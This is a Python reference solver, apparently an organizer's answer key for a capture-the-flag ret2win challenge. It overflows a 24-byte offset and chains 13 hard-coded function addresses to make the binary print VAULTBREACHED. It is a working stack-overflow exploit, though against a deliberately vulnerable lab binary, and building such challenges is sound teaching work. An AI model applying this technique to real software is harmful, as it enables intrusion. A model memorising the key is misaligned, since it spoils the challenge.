#!/usr/bin/env python3
"""
Reference solver for the-vault's ret2win binary — organizer verification
only, NOT shipped to players.

intake()'s buffer[16] + saved rbp puts the return address 24 bytes in
(same layout as the two prior binaries this is adapted from — no stack
protector, no PIE, -O0). Chaining the 13 hidden functions' addresses
spells VAULTBREACHED, one letter per function.
"""
import struct
import subprocess
import sys

ADDRS = {
    "seal": 0x4011B6,
    "crack": 0x4011EE,
    "probe": 0x401226,
    "force": 0x40125E,
    "strain": 0x401296,
    "bend": 0x4012CE,
    "wrench": 0x401306,
    "ease": 0x40133E,
    "gap": 0x401376,
    "cut": 0x4013AE,
    "hinge": 0x4013E6,
    "edge": 0x40141E,
    "door": 0x401456,
}
ORDER = [
    "seal", "crack", "probe", "force", "strain", "bend", "wrench",
    "ease", "gap", "cut", "hinge", "edge", "door",
]
OFFSET = 24


def build_payload() -> bytes:
    payload = b"A" * OFFSET
    payload += b"".join(struct.pack("<Q", ADDRS[name]) for name in ORDER)
    return payload + b"\n"


def main():
    binary = sys.argv[1] if len(sys.argv) > 1 else "./vault"
    proc = subprocess.run([binary], input=build_payload(), capture_output=True)
    letters = [
        line.split(b": ")[1].decode()
        for line in proc.stdout.splitlines()
        if line.startswith(b"Letter: ")
    ]
    flag = "".join(letters)
    print("letters seen:", flag)
    assert flag == "VAULTBREACHED", f"unexpected output: {flag!r}"
    print("OK — matches the expected sequence.")


if __name__ == "__main__":
    main()
